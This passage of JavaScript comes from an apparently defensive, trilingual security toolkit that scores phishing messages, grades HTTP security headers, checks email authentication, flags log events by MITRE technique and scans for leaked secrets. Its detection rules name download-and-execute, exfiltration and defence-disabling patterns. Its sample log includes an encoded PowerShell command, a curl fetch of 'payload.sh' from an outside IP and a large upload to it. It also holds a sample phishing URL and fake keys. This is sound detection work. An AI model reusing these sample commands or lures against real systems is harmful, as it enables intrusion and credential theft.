        add(30,"red","انتحال محتمل لعلامة «"+brand.name+"» في النطاق","Possible brand impersonation: "+brand.name+" in domain","Mogelijke merkimmitatie: "+brand.name+" in domein","اسم العلامة داخل نطاق لا يعود لها مؤشر تصيّد كلاسيكي.","A brand name inside a domain it does not own is a classic phishing sign.","Een merknaam in een domein dat niet van dat merk is, is een klassiek phishing-teken.");
        break;
      }
    }
    var pathWords=CRED_WORDS.filter(function(w){ return (host+url.pathname).toLowerCase().indexOf(w)>-1; });
    if(pathWords.length>=2) add(10,"amber","كلمات حساسة في الرابط ("+pathWords.join(", ")+")","URL contains credential-related words ("+pathWords.join(", ")+")","URL bevat inlog-gerelateerde woorden ("+pathWords.join(", ")+")","كلمات مثل login وverify في الرابط نفسه تستدعي الحذر.","Words like login/verify inside the URL itself call for caution.","Woorden als login/verify in de URL zelf vragen om voorzichtigheid.");
  });
  var urg=URGENCY.filter(function(w){ return lower.indexOf(w)>-1; });
  if(urg.length) add(Math.min(25,8+urg.length*5),"orange","لغة استعجال وتهديد","Urgency / threat language","Urgentie- / dreigtaal","الضغط الزمني يدفعك للنقر دون تفكير: «"+urg.slice(0,3).join("، ")+"»","Time pressure pushes you to click without thinking: \""+urg.slice(0,3).join(", ")+"\"","Tijdsdruk duwt je om zonder nadenken te klikken: \""+urg.slice(0,3).join(", ")+"\"");
  if(/\b(dear customer|dear user|beste klant|geachte klant|عزيزي العميل)\b/i.test(text))
    add(6,"amber","تحية عامة بدل اسمك","Generic greeting instead of your name","Algemene aanhef in plaats van je naam","","","");
  if(/\.(exe|scr|bat|cmd|js|vbs|jar|msi|dmg|iso|img)\b/i.test(text))
    add(20,"red","مرفق أو ملف تنفيذي خطير","Dangerous executable attachment/file","Gevaarlijke uitvoerbare bijlage/bestand","الملفات التنفيذية غير المتوقعة وسيلة شائعة لنشر البرمجيات الخبيثة.","Unexpected executables are a common malware delivery method.","Onverwachte uitvoerbare bestanden zijn een veelgebruikte malware-methode.");
  if(/\b(bit\.ly|tinyurl\.com|t\.co|goo\.gl|rb\.gy|cutt\.ly)\b/i.test(text))
    add(12,"amber","رابط مختصر يخفي الوجهة","Shortened URL hides destination","Verkorte URL verbergt bestemming","لا يمكنك معرفة أين يذهب الرابط قبل النقر.","You cannot see where the link goes before clicking.","Je kunt niet zien waar de link heen gaat voor je klikt.");
  if(CRED_REQ.some(function(w){ return lower.indexOf(w)>-1; }))
    add(20,"red","طلب بيانات اعتماد أو رموز تحقق","Requests credentials or verification codes","Vraagt om inloggegevens of verificatiecodes","لا جهة شرعية تطلب كلمة مرورك أو رمز التحقق عبر رسالة.","No legitimate party asks for your password or code by message.","Geen legitieme partij vraagt per bericht om je wachtwoord of code.");
  if(/\.(zip|rar|7z)\b/i.test(text) && urls.length)
    add(8,"amber","أرشيف مضغوط مرتبط بالرسالة","Compressed archive linked in message","Gecomprimeerd archief in bericht","الأرشيفات قد تخفي ملفات تنفيذية عن الفحص.","Archives can hide executables from scanning.","Archieven kunnen uitvoerbare bestanden verbergen voor scanning.");
  score=Math.min(100,score);
  return {score:score,findings:findings};
}
/* PARITY-END: phishing */
var PH_SAMPLE_BAD = "URGENT: Your PayPal account has been suspended! Unusual activity detected. Verify now within 24 hours or your account will be closed. Confirm your identity and enter your password here: http://paypal-secure-verify.xn--paypa1-7ya.top@185.220.101.47/login";
var PH_SAMPLE_GOOD = "Hi team, the meeting notes are ready on our intranet: https://intranet.example.com/notes/weekly. No action needed — read them whenever you have time this week. Thanks!";
function runPhishing(){
  var text=document.getElementById("phInput").value.trim();
  var empty=document.getElementById("phEmpty"), box=document.getElementById("phResult");
  if(!text){ empty.hidden=false; box.hidden=true; return; }
  empty.hidden=true;
  var r=analyzePhishing(text), sev=sevOf(r.score);
  var verdict = r.score>=50?T("phVerdictBad"):(r.score>=25?T("phVerdictMid"):T("phVerdictGood"));
  var steps = r.score>=25 ? [
    L3("لا تنقر أي رابط ولا تفتح المرفقات.","Do not click any link or open attachments.","Klik op geen enkele link en open geen bijlagen."),
    L3("تواصل مع الجهة المزعومة عبر موقعها أو رقمها الرسمي فقط.","Contact the claimed sender only via its official site or number.","Benader de vermeende afzender alleen via haar officiële site of nummer."),
    L3("أبلغ عن الرسالة كتصيّد ثم احذفها.","Report the message as phishing, then delete it.","Meld het bericht als phishing en verwijder het."),
    L3("إن أدخلت بياناتك: غيّر كلمة المرور فوراً من جهاز نظيف وفعّل المصادقة الثنائية.","If you entered data: change your password at once from a clean device and enable MFA.","Heb je gegevens ingevoerd: wijzig direct je wachtwoord vanaf een schoon apparaat en schakel MFA in.")
  ] : [
    L3("تحقق دائماً من نطاق المرسل قبل إدخال أي بيانات.","Always verify the sender domain before entering any data.","Verifieer altijd het afzenderdomein voordat je gegevens invoert."),
    L3("فعّل المصادقة الثنائية على حساباتك المهمة.","Enable MFA on your important accounts.","Schakel MFA in op je belangrijke accounts.")
  ];
  box.innerHTML='<div class="score-head">'+ringHTML(r.score,sevColor(sev))
    +'<div><span class="sev '+sev.toLowerCase()+'">'+esc(T("sev_"+sev))+'</span><p class="verdict">'+esc(verdict)+'</p></div></div>'
    +findingsHTML(r.findings)+nextStepsHTML(steps);
  box.hidden=false;
  RESULTS.phishing={score:r.score,severity:sev,summary:verdict,findings:r.findings.map(function(f){return f.title;})};
}

/* ================= Headers ================= */
var HEADER_DEFS=[
 {key:"content-security-policy",name:"Content-Security-Policy",ar:"يحدد مصادر المحتوى المسموحة ويقلل خطر XSS.",en:"Restricts allowed content sources and reduces XSS risk.",nl:"Beperkt toegestane contentbronnen en vermindert XSS-risico."},
 {key:"strict-transport-security",name:"Strict-Transport-Security (HSTS)",ar:"يجبر المتصفح على HTTPS دائماً.",en:"Forces browsers to always use HTTPS.",nl:"Dwingt browsers altijd HTTPS te gebruiken."},
 {key:"x-content-type-options",name:"X-Content-Type-Options",ar:"يمنع تخمين نوع المحتوى (nosniff).",en:"Prevents MIME-type sniffing (nosniff).",nl:"Voorkomt MIME-type-sniffing (nosniff)."},
 {key:"x-frame-options",name:"X-Frame-Options / frame-ancestors",ar:"يمنع تضمين موقعك في إطارات خبيثة (Clickjacking).",en:"Prevents your site being framed maliciously (clickjacking).",nl:"Voorkomt kwaadaardige framing van je site (clickjacking)."},
 {key:"referrer-policy",name:"Referrer-Policy",ar:"يتحكم بما يُسرَّب من عنوان الصفحة للمواقع الأخرى.",en:"Controls how much URL information leaks to other sites.",nl:"Bepaalt hoeveel URL-informatie naar andere sites lekt."},
 {key:"permissions-policy",name:"Permissions-Policy",ar:"يقيّد ميزات المتصفح مثل الكاميرا والموقع.",en:"Restricts browser features such as camera and geolocation.",nl:"Beperkt browserfuncties zoals camera en geolocatie."},
 {key:"cross-origin-opener-policy",name:"Cross-Origin-Opener-Policy",ar:"يعزل سياق التصفح عن النوافذ الأخرى.",en:"Isolates the browsing context from other windows.",nl:"Isoleert de browsingcontext van andere vensters."},
 {key:"cross-origin-embedder-policy",name:"Cross-Origin-Embedder-Policy",ar:"يفرض عزل الموارد عبر الأصول (مكافأة).",en:"Requires cross-origin resource isolation (bonus).",nl:"Vereist cross-origin resource-isolatie (bonus)."},
 {key:"cross-origin-resource-policy",name:"Cross-Origin-Resource-Policy",ar:"يمنع مواقع أخرى من تحميل مواردك.",en:"Stops other sites from loading your resources.",nl:"Voorkomt dat andere sites je resources laden."}
];
function parseHeaders(text){
  var map={};
  text.split(/\r?\n/).forEach(function(line){
    var m=line.match(/^\s*([A-Za-z0-9-]+)\s*:\s*(.*)$/);
    if(m) map[m[1].toLowerCase()]=m[2].trim();
  });
  return map;
}
var HD_SAMPLE="HTTP/2 200\nContent-Type: text/html; charset=utf-8\nServer: nginx\nX-Content-Type-Options: nosniff\nCache-Control: no-store";
/* PARITY-BEGIN: headers — weighted grading mirrors lib/headers.js gradeHeaders() exactly.
   test/parity.test.js extracts this block and asserts UI score/grade === CLI. */
function gradeHeadersUI(h){
  var findings=[], score=0;
  function add(points,status,header){ findings.push({header:header,status:status,points:points}); }
  var csp=h["content-security-policy"];
  if(!csp) add(0,"missing","content-security-policy");
  else{
    var pts=25, issues=0;
    if(/unsafe-inline/i.test(csp)){ pts-=8; issues++; }
    if(/unsafe-eval/i.test(csp)){ pts-=7; issues++; }
    if(!/default-src|script-src/i.test(csp)){ pts-=5; issues++; }
    if(/(^|[\s;])\*(?=[\s;]|$)/.test(csp)){ pts-=5; issues++; }
    pts=Math.max(pts,5); score+=pts;
    add(pts,issues?"weak":"ok","content-security-policy");
  }
  var hsts=h["strict-transport-security"];
  if(!hsts) add(0,"missing","strict-transport-security");
  else{
    var m=hsts.match(/max-age\s*=\s*(\d+)/i), age=m?Number(m[1]):0;
    var hp=age>=31536000?20:age>=86400?12:5, hIssues=0;
    if(age<31536000) hIssues++;
    if(!/includesubdomains/i.test(hsts)){ hp-=2; hIssues++; }
    hp=Math.max(hp,0); score+=hp;
    add(hp,hIssues?"weak":"ok","strict-transport-security");
  }
  if(/nosniff/i.test(h["x-content-type-options"]||"")){ score+=15; add(15,"ok","x-content-type-options"); }
  else add(0,"missing","x-content-type-options");
  var xfo=h["x-frame-options"], frameAncestors=csp&&/frame-ancestors/i.test(csp);
  if(frameAncestors||/deny|sameorigin/i.test(xfo||"")){ score+=15; add(15,"ok","x-frame-options"); }
  else add(0,"missing","x-frame-options");
  var rp=h["referrer-policy"];
  if(!rp) add(0,"missing","referrer-policy");
  else if(/unsafe-url|no-referrer-when-downgrade/i.test(rp)){ score+=4; add(4,"weak","referrer-policy"); }
  else{ score+=10; add(10,"ok","referrer-policy"); }
  if(h["permissions-policy"]||h["feature-policy"]){ score+=10; add(10,"ok","permissions-policy"); }
  else add(0,"missing","permissions-policy");
  [["cross-origin-opener-policy",2],["cross-origin-embedder-policy",2],["cross-origin-resource-policy",1]].forEach(function(b){
    if(h[b[0]]){ score+=b[1]; add(b[1],"ok",b[0]); } else add(0,"bonus-missing",b[0]);
  });
  score=Math.min(100,score);
  var grade=score>=90?"A":score>=75?"B":score>=60?"C":score>=40?"D":"F";
  return {score:score,grade:grade,findings:findings};
}
/* PARITY-END: headers */
function runHeaders(){
  var text=document.getElementById("hdInput").value.trim();
  var empty=document.getElementById("hdEmpty"), box=document.getElementById("hdResult");
  if(!text){ empty.hidden=false; box.hidden=true; return; }
  empty.hidden=true;
  var map=parseHeaders(text);
  var graded=gradeHeadersUI(map);
  var defByKey={}; HEADER_DEFS.forEach(function(h){ defByKey[h.key]=h; });
  var present=graded.findings.filter(function(x){return x.status==="ok"||x.status==="weak";}).length;
  var findings=graded.findings.map(function(x){
    var h=defByKey[x.header]||{name:x.header,ar:"",en:"",nl:""};
    var label=x.status==="ok"?T("hdPresent"):x.status==="weak"?L3("ضعيفة","Weak","Zwak"):x.status==="bonus-missing"?L3("مكافأة غائبة","Bonus missing","Bonus ontbreekt"):T("hdMissing");
    return {level:x.status==="ok"?"green":x.status==="weak"?"amber":x.status==="bonus-missing"?"amber":"red",
      title:label+": "+h.name+" (+"+x.points+")",
      desc:L3(h.ar,h.en,h.nl)+(map[x.header]?" — "+map[x.header]:"")};
  });
  var score=graded.score, grade=graded.grade;
  var sev=score>=75?"LOW":score>=50?"MEDIUM":score>=25?"HIGH":"CRITICAL";
  var nginx='add_header Content-Security-Policy "default-src \'self\'; frame-ancestors \'none\'; base-uri \'self\'" always;\nadd_header Strict-Transport-Security "max-age=31536000; includeSubDomains" always;\nadd_header X-Content-Type-Options "nosniff" always;\nadd_header X-Frame-Options "DENY" always;\nadd_header Referrer-Policy "strict-origin-when-cross-origin" always;\nadd_header Permissions-Policy "camera=(), microphone=(), geolocation=()" always;\nadd_header Cross-Origin-Opener-Policy "same-origin" always;\nadd_header Cross-Origin-Resource-Policy "same-origin" always;';
  var apache='<IfModule mod_headers.c>\n  Header always set Content-Security-Policy "default-src \'self\'; frame-ancestors \'none\'; base-uri \'self\'"\n  Header always set Strict-Transport-Security "max-age=31536000; includeSubDomains"\n  Header always set X-Content-Type-Options "nosniff"\n  Header always set X-Frame-Options "DENY"\n  Header always set Referrer-Policy "strict-origin-when-cross-origin"\n  Header always set Permissions-Policy "camera=(), microphone=(), geolocation=()"\n  Header always set Cross-Origin-Opener-Policy "same-origin"\n  Header always set Cross-Origin-Resource-Policy "same-origin"\n</IfModule>';
  var express='// Express (or use helmet)\napp.use((req, res, next) => {\n  res.setHeader("Content-Security-Policy", "default-src \'self\'; frame-ancestors \'none\'; base-uri \'self\'");\n  res.setHeader("Strict-Transport-Security", "max-age=31536000; includeSubDomains");\n  res.setHeader("X-Content-Type-Options", "nosniff");\n  res.setHeader("X-Frame-Options", "DENY");\n  res.setHeader("Referrer-Policy", "strict-origin-when-cross-origin");\n  res.setHeader("Permissions-Policy", "camera=(), microphone=(), geolocation=()");\n  res.setHeader("Cross-Origin-Opener-Policy", "same-origin");\n  res.setHeader("Cross-Origin-Resource-Policy", "same-origin");\n  next();\n});';
  box.innerHTML='<div class="score-head">'+ringHTML(score,sevColor(sev))
    +'<div><span class="sev '+sev.toLowerCase()+'">'+esc(T("hdGrade"))+': '+grade+'</span>'
    +'<p class="verdict">'+present+' / 9 — '+esc(L3("ترويسات أمان موجودة","security headers present","security-headers aanwezig"))+'</p></div></div>'
    +findingsHTML(findings)
    +'<h4 style="margin:20px 0 4px">'+esc(T("hdFix"))+'</h4>'
    +'<div class="seg" role="group" aria-label="Server" id="hdSeg">'
    +'<button type="button" data-srv="nginx" aria-pressed="true">Nginx</button>'
    +'<button type="button" data-srv="apache" aria-pressed="false">Apache</button>'
    +'<button type="button" data-srv="express" aria-pressed="false">Express</button></div>'
    +'<pre class="code" id="hdSnippet"></pre>'
    +'<div class="row"><button type="button" class="btn" id="hdCopy">'+esc(T("copy"))+'</button></div>';
  box.hidden=false;
  var snippets={nginx:nginx,apache:apache,express:express}, cur="nginx";
  var pre=document.getElementById("hdSnippet"); pre.textContent=snippets[cur];
  box.querySelectorAll("#hdSeg button").forEach(function(b){
    b.addEventListener("click",function(){
      cur=b.getAttribute("data-srv"); pre.textContent=snippets[cur];
      box.querySelectorAll("#hdSeg button").forEach(function(x){x.setAttribute("aria-pressed",x===b?"true":"false");});
    });
  });
  document.getElementById("hdCopy").addEventListener("click",function(){ copyText(snippets[cur]); });
  RESULTS.headers={score:score,grade:grade,present:present+"/9",findings:findings.map(function(f){return f.title;})};
}

/* ================= Email ================= */
function domainOf(v){
  if(!v) return "";
  var m=String(v).match(/@([A-Za-z0-9.-]+)/);
  return m?m[1].toLowerCase().replace(/[>\s]+$/,""):"";
}
var EM_SAMPLE_BAD="From: PayPal Support <support@paypal.com>\nReturn-Path: <bounce@mailer-verify.top>\nReply-To: <help@paypal-secure-verify.top>\nAuthentication-Results: mx.example.com; spf=fail smtp.mailfrom=mailer-verify.top; dkim=none; dmarc=fail header.from=paypal.com";
var EM_SAMPLE_GOOD="From: Example Team <team@example.com>\nReturn-Path: <team@example.com>\nReply-To: <team@example.com>\nAuthentication-Results: mx.example.com; spf=pass smtp.mailfrom=example.com; dkim=pass header.d=example.com; dmarc=pass header.from=example.com";
function runEmail(){
  var text=document.getElementById("emInput").value.trim();
  var empty=document.getElementById("emEmpty"), box=document.getElementById("emResult");
  if(!text){ empty.hidden=false; box.hidden=true; return; }
  empty.hidden=true;
  var map=parseHeaders(text.replace(/\r?\n[ \t]+/g," "));
  var auth=(map["authentication-results"]||"").toLowerCase();
  var fromD=domainOf(map["from"]), rpD=domainOf(map["return-path"]), rtD=domainOf(map["reply-to"]);
  var findings=[], score=0;
  function check(name){
    var m=auth.match(new RegExp(name+"\\s*=\\s*(pass|fail|softfail|neutral|none|temperror|permerror)"));
    return m?m[1]:null;
  }
  [["SPF","spf",25],["DKIM","dkim",25],["DMARC","dmarc",30]].forEach(function(c){
    var v=check(c[1]);
    if(v==="pass") findings.push({level:"green",title:c[0]+": pass",desc:L3("المصادقة ناجحة.","Authentication passed.","Authenticatie geslaagd.")});
    else if(v){ score+=c[2]; findings.push({level:"red",title:c[0]+": "+v,desc:L3("فشل المصادقة مؤشر قوي على الانتحال أو إعداد خاطئ.","Authentication failure is a strong spoofing or misconfiguration sign.","Authenticatiefalen is een sterk teken van spoofing of misconfiguratie.")}); }
    else { score+=Math.round(c[2]/2); findings.push({level:"amber",title:c[0]+": "+L3("غير مذكور","not reported","niet gerapporteerd"),desc:L3("لم نجد نتيجة "+c[0]+" في الترويسات الملصقة.","No "+c[0]+" result found in the pasted headers.","Geen "+c[0]+"-resultaat gevonden in de geplakte headers.")}); }
  });
  if(fromD && rpD && fromD!==rpD && !rpD.endsWith("."+fromD)){
    score+=20; findings.push({level:"red",title:L3("اختلاف نطاق From عن Return-Path","From domain differs from Return-Path","From-domein verschilt van Return-Path"),desc:"From: "+fromD+" · Return-Path: "+rpD});
  } else if(fromD && rpD){
    findings.push({level:"green",title:L3("نطاقا From وReturn-Path متطابقان","From and Return-Path domains align","From- en Return-Path-domeinen komen overeen"),desc:fromD});
  }
  if(fromD && rtD && fromD!==rtD && !rtD.endsWith("."+fromD)){
    score+=15; findings.push({level:"orange",title:L3("نطاق Reply-To مختلف عن From","Reply-To domain differs from From","Reply-To-domein verschilt van From"),desc:"From: "+fromD+" · Reply-To: "+rtD});
  }
  score=Math.min(100,score);
  var sev=sevOf(score);
  var verdict=score>=50?L3("احتمال انتحال عالٍ — لا تثق بهذه الرسالة.","High spoofing likelihood — do not trust this message.","Hoge kans op spoofing — vertrouw dit bericht niet.")
    :score>=25?L3("مؤشرات مقلقة — تحقق من المرسل عبر قناة أخرى.","Worrying indicators — verify the sender via another channel.","Zorgwekkende indicatoren — verifieer de afzender via een ander kanaal.")
    :L3("المصادقة سليمة ظاهرياً — ابقَ حذراً من المحتوى نفسه.","Authentication looks sound — still stay alert to the content itself.","Authenticatie lijkt in orde — blijf alert op de inhoud zelf.");
  var steps=[
    L3("للمالكين: انشر سجلات SPF وDKIM وDMARC لنطاقك وابدأ DMARC بـ p=none ثم شدّد إلى reject.","Domain owners: publish SPF, DKIM, and DMARC records; start DMARC at p=none, then tighten to reject.","Domeineigenaren: publiceer SPF-, DKIM- en DMARC-records; begin DMARC met p=none en verscherp naar reject."),
    L3("للمستقبِلين: عند فشل المصادقة عامل الرسالة كتصيّد ولا تنقر روابطها.","Recipients: on authentication failure, treat the message as phishing and do not click its links.","Ontvangers: behandel het bericht bij authenticatiefalen als phishing en klik niet op links.")
  ];
  box.innerHTML='<div class="score-head">'+ringHTML(score,sevColor(sev))
    +'<div><span class="sev '+sev.toLowerCase()+'">'+esc(T("sev_"+sev))+'</span><p class="verdict">'+esc(verdict)+'</p></div></div>'
    +findingsHTML(findings)+nextStepsHTML(steps);
  box.hidden=false;
  RESULTS.email={score:score,severity:sev,summary:verdict,findings:findings.map(function(f){return f.title;})};
}

/* ================= Logs ================= */
var LOG_RULES=[
 {re:/failed password|authentication failure|login failed|failed login|invalid user|خطأ في تسجيل الدخول/i,mitre:"T1110",sev:"HIGH",ar:"محاولة تسجيل دخول فاشلة (تخمين كلمات المرور)",en:"Failed login attempt (brute force)",nl:"Mislukte inlogpoging (brute force)"},
 {re:/accepted password|accepted publickey|session opened|login successful|successful login/i,mitre:"T1078",sev:"MEDIUM",ar:"تسجيل دخول ناجح — تحقق أنه شرعي خاصة بعد فشل متكرر",en:"Successful login — verify it is legitimate, especially after failures",nl:"Succesvolle login — verifieer legitimiteit, zeker na mislukkingen"},
 {re:/useradd|new user|account created|create account|إنشاء حساب/i,mitre:"T1136",sev:"HIGH",ar:"إنشاء حساب جديد",en:"New account created",nl:"Nieuw account aangemaakt"},
 {re:/powershell.*(-enc|-encodedcommand|invoke-expression|iex|downloadstring|bypass)/i,mitre:"T1059.001",sev:"CRITICAL",ar:"PowerShell مشبوه (ترميز/تنزيل وتنفيذ)",en:"Suspicious PowerShell (encoded / download-and-execute)",nl:"Verdachte PowerShell (gecodeerd / download-en-uitvoeren)"},
 {re:/disable.*(defender|antivirus|firewall)|stop-service.*defend|set-mppreference.*disable|تعطيل الحماية/i,mitre:"T1562.001",sev:"CRITICAL",ar:"تعطيل أدوات الحماية",en:"Impairing defenses (AV/firewall disabled)",nl:"Verdediging uitschakelen (AV/firewall uit)"},
 {re:/(curl|wget).*(http|\d+\.\d+\.\d+\.\d+)|certutil.*-urlcache|bitsadmin.*transfer/i,mitre:"T1105",sev:"HIGH",ar:"تنزيل أدوات/ملفات من الخارج",en:"External tool/file download",nl:"Externe tool/bestandsdownload"},
 {re:/bytes (sent|transferred)|upload(ed)?\s+\d+\s*(mb|gb)|exfil|data transfer.*\d+\s*(mb|gb)/i,mitre:"T1041",sev:"HIGH",ar:"نقل بيانات كبير محتمل (تسريب)",en:"Possible large data transfer (exfiltration)",nl:"Mogelijke grote datatransfer (exfiltratie)"},
 {re:/sudo.*(root|ALL)|privilege escalation|added to.*(admin|sudo|wheel) group|usermod.*-aG/i,mitre:"T1068",sev:"HIGH",ar:"تصعيد صلاحيات أو منح صلاحيات إدارية",en:"Privilege escalation / admin rights granted",nl:"Privilege-escalatie / adminrechten toegekend"},
 {re:/port scan|nmap|masscan|syn scan|فحص منافذ/i,mitre:"T1046",sev:"MEDIUM",ar:"فحص منافذ/استطلاع شبكي",en:"Port scanning / network discovery",nl:"Poortscannen / netwerkverkenning"},
 {re:/ransom|encrypted files|\.locked\b|your files have been|فدية/i,mitre:"T1486",sev:"CRITICAL",ar:"مؤشرات تشفير/فدية",en:"Encryption / ransomware indicators",nl:"Encryptie-/ransomware-indicatoren"},
 {re:/cron|scheduled task|schtasks.*\/create|systemd.*timer|persistence/i,mitre:"T1053",sev:"MEDIUM",ar:"مهمة مجدولة (احتمال ثبات/استمرارية)",en:"Scheduled task (possible persistence)",nl:"Geplande taak (mogelijke persistentie)"},
 {re:/sql injection|union select|'\s*or\s*1=1|<script|onerror\s*=/i,mitre:"T1190",sev:"HIGH",ar:"محاولة حقن/استغلال تطبيق ويب",en:"Web injection/exploitation attempt",nl:"Web-injectie/exploitatiepoging"}
];
var LG_SAMPLE=[
 "Jan 12 03:14:01 srv sshd[2211]: Failed password for invalid user admin from 185.220.101.47 port 51234 ssh2",
 "Jan 12 03:14:03 srv sshd[2211]: Failed password for root from 185.220.101.47 port 51240 ssh2",
 "Jan 12 03:14:05 srv sshd[2211]: Failed password for root from 185.220.101.47 port 51244 ssh2",
 "Jan 12 03:15:40 srv sshd[2305]: Accepted password for deploy from 185.220.101.47 port 51300 ssh2",
 "Jan 12 03:16:02 srv useradd[2401]: new user: name=svc_backup, UID=1005",
 "Jan 12 03:17:11 srv powershell: powershell -enc aQBmACAAKABpAGUAeAAgACgAbgBlAHcALQBvAGIAagBlAGMAdAApACkA",
 "Jan 12 03:18:00 srv curl http://185.220.101.47/payload.sh -o /tmp/p.sh",
 "Jan 12 03:20:45 srv net: upload 850 MB data transfer to 185.220.101.47"
].join("\n");
function runLogs(){
  var text=document.getElementById("lgInput").value.trim();
  var empty=document.getElementById("lgEmpty"), box=document.getElementById("lgResult");
  if(!text){ empty.hidden=false; box.hidden=true; return; }
  empty.hidden=true;
  var lines=text.split(/\r?\n/).filter(function(l){return l.trim();});
  var events=[], failCount=0, successAfterFail=false;
  lines.forEach(function(line,idx){
    LOG_RULES.forEach(function(rule){
      if(rule.re.test(line)){
        events.push({line:idx+1,mitre:rule.mitre,sev:rule.sev,title:L3(rule.ar,rule.en,rule.nl),raw:line.trim().slice(0,160)});
        if(rule.mitre==="T1110") failCount++;
        if(rule.mitre==="T1078" && failCount>=2) successAfterFail=true;
      }
    });
  });
  if(!events.length){
    box.innerHTML='<p class="empty-msg" style="margin-top:0">'+esc(T("lgNone"))+'</p>';
    box.hidden=false; RESULTS.logs={events:0,summary:T("lgNone")}; return;
  }
  var order={CRITICAL:0,HIGH:1,MEDIUM:2,LOW:3};
  var worst=events.slice().sort(function(a,b){return order[a.sev]-order[b.sev];})[0].sev;
  var findings=events.map(function(e){
    return {level:e.sev==="CRITICAL"?"red":e.sev==="HIGH"?"orange":"amber",mitre:e.mitre,
      title:e.title+" — "+L3("سطر","line","regel")+" "+e.line, desc:e.raw};
  });
  if(successAfterFail) findings.unshift({level:"red",mitre:"T1078",
    title:L3("دخول ناجح بعد محاولات فاشلة متكررة — احتمال اختراق فعلي","Successful login after repeated failures — possible actual compromise","Succesvolle login na herhaalde mislukkingen — mogelijke echte compromittering"),
    desc:L3("غيّر كلمة المرور فوراً، ألغِ الجلسات، وراجع نشاط الحساب.","Change the password at once, revoke sessions, and review account activity.","Wijzig direct het wachtwoord, trek sessies in en controleer accountactiviteit.")});
  var steps=[
    L3("احتوِ: اعزل الجهاز/الحساب المتأثر وغيّر بيانات الاعتماد من جهاز نظيف.","Contain: isolate the affected host/account and rotate credentials from a clean device.","Beperk: isoleer de getroffen host/account en roteer inloggegevens vanaf een schoon apparaat."),
    L3("فعّل المصادقة الثنائية وقيّد SSH بالمفاتيح وقوائم السماح.","Enforce MFA and restrict SSH to keys plus allowlists.","Handhaaf MFA en beperk SSH tot sleutels plus allowlists."),
    L3("احفظ السجلات كاملة للتحقيق قبل أي تنظيف.","Preserve full logs for investigation before any cleanup.","Bewaar volledige logs voor onderzoek vóór enige opschoning.")
  ];
  box.innerHTML='<div class="score-head"><div><span class="sev '+worst.toLowerCase()+'">'+esc(T("sev_"+worst))+'</span>'
    +'<p class="verdict">'+events.length+' '+esc(T("lgEvents"))+' · '+lines.length+' '+esc(L3("سطراً","lines","regels"))+'</p></div></div>'
    +findingsHTML(findings)+nextStepsHTML(steps);
  box.hidden=false;
  RESULTS.logs={events:events.length,worstSeverity:worst,findings:findings.map(function(f){return (f.mitre?f.mitre+" ":"")+f.title;})};
}

/* ================= Secrets & password ================= */
var SECRET_PATTERNS=[
 {re:/AKIA[0-9A-Z]{16}/g,name:"AWS Access Key ID"},
 {re:/ghp_[A-Za-z0-9]{36,}/g,name:"GitHub Personal Access Token"},
 {re:/github_pat_[A-Za-z0-9_]{20,}/g,name:"GitHub Fine-grained Token"},
 {re:/sk_live_[A-Za-z0-9]{16,}/g,name:"Stripe Live Secret Key"},
 {re:/AIza[0-9A-Za-z\-_]{35}/g,name:"Google API Key"},
 {re:/xox[baprs]-[A-Za-z0-9-]{10,}/g,name:"Slack Token"},
 {re:/eyJ[A-Za-z0-9_-]{10,}\.eyJ[A-Za-z0-9_-]{10,}\.[A-Za-z0-9_-]{10,}/g,name:"JWT"},
 {re:/-----BEGIN (?:RSA |EC |OPENSSH )?PRIVATE KEY-----/g,name:"Private Key"},
 {re:/(?:password|passwd|pwd|secret|api[_-]?key)\s*[:=]\s*["'][^"'\s]{6,}["']/gi,name:"Hard-coded credential"}
];
function maskSecret(s){
  if(s.length<=8) return s.slice(0,2)+"••••";
  return s.slice(0,4)+"••••••••"+s.slice(-4);
}
var SC_SAMPLE='// config example (fake sample values)\nconst awsKey = "AKIAIOSFODNN7EXAMPLE";\nconst githubToken = "ghp_1234567890abcdefghij1234567890abcd";\nconst stripe = "sk_' + 'live_51H7exampleFAKEkey000000";\npassword = "Summer2024!"';
function runSecrets(){
  var text=document.getElementById("scInput").value;
  var empty=document.getElementById("scEmpty"), box=document.getElementById("scResult");
  if(!text.trim()){ empty.hidden=false; box.hidden=true; return; }
  empty.hidden=true;
  var findings=[], total=0;
  SECRET_PATTERNS.forEach(function(p){
    var matches=text.match(p.re)||[];
    matches.forEach(function(m){
      total++;
      findings.push({level:"red",title:p.name+" — "+maskSecret(m),
        desc:L3("اعتبره مكشوفاً: ألغِه ودوّره فوراً، ثم احذفه من الكود والسجلات وتاريخ Git.","Treat as exposed: revoke and rotate it immediately, then purge it from code, logs, and Git history.","Beschouw als blootgesteld: trek direct in en roteer, verwijder daarna uit code, logs en Git-geschiedenis.")});
    });
  });
  if(!total){
    box.innerHTML='<div class="score-head"><div><span class="sev low">'+esc(T("sev_LOW"))+'</span><p class="verdict">'+esc(T("scClean"))+'</p></div></div>';
    box.hidden=false; RESULTS.secrets={found:0,summary:T("scClean")}; return;
  }
  var sev=total>=3?"CRITICAL":"HIGH";
  var steps=[
    L3("ألغِ كل سر مكشوف وأصدر بديلاً — الحذف من الكود وحده لا يكفي.","Revoke every exposed secret and issue replacements — deleting from code alone is not enough.","Trek elk blootgesteld geheim in en geef vervangers uit — alleen verwijderen uit code is niet genoeg."),
    L3("انقل الأسرار إلى متغيرات بيئة أو مدير أسرار، وأضف فحص أسرار قبل الالتزام (pre-commit).","Move secrets to environment variables or a secrets manager, and add pre-commit secret scanning.","Verplaats secrets naar omgevingsvariabelen of een secrets manager en voeg pre-commit secret-scanning toe."),
    L3("راجع سجلات استخدام المفاتيح بحثاً عن نشاط غريب.","Review key-usage logs for unfamiliar activity.","Controleer logs van sleutelgebruik op onbekende activiteit.")
  ];
  box.innerHTML='<div class="score-head"><div><span class="sev '+sev.toLowerCase()+'">'+esc(T("sev_"+sev))+'</span>'
    +'<p class="verdict">'+total+' '+esc(L3("سرّاً مكشوفاً محتملاً","potential exposed secrets","mogelijke blootgestelde secrets"))+'</p></div></div>'
    +findingsHTML(findings)+nextStepsHTML(steps);
  box.hidden=false;
  RESULTS.secrets={found:total,severity:sev,findings:findings.map(function(f){return f.title;})};
}
var COMMON_PW=["password","123456","qwerty","letmein","admin","welcome","12345678","football","monkey","dragon","كلمة","مرحبا","welkom","wachtwoord"];
function passwordStrength(pw){
  if(!pw) return null;
  var pool=0;
  if(/[a-z]/.test(pw)) pool+=26;
  if(/[A-Z]/.test(pw)) pool+=26;
  if(/[0-9]/.test(pw)) pool+=10;
  if(/[^A-Za-z0-9]/.test(pw)) pool+=33;
  if(/[\u0600-\u06FF]/.test(pw)) pool+=36;
  var entropy=pw.length*Math.log2(Math.max(pool,2));
  var feedback=[];
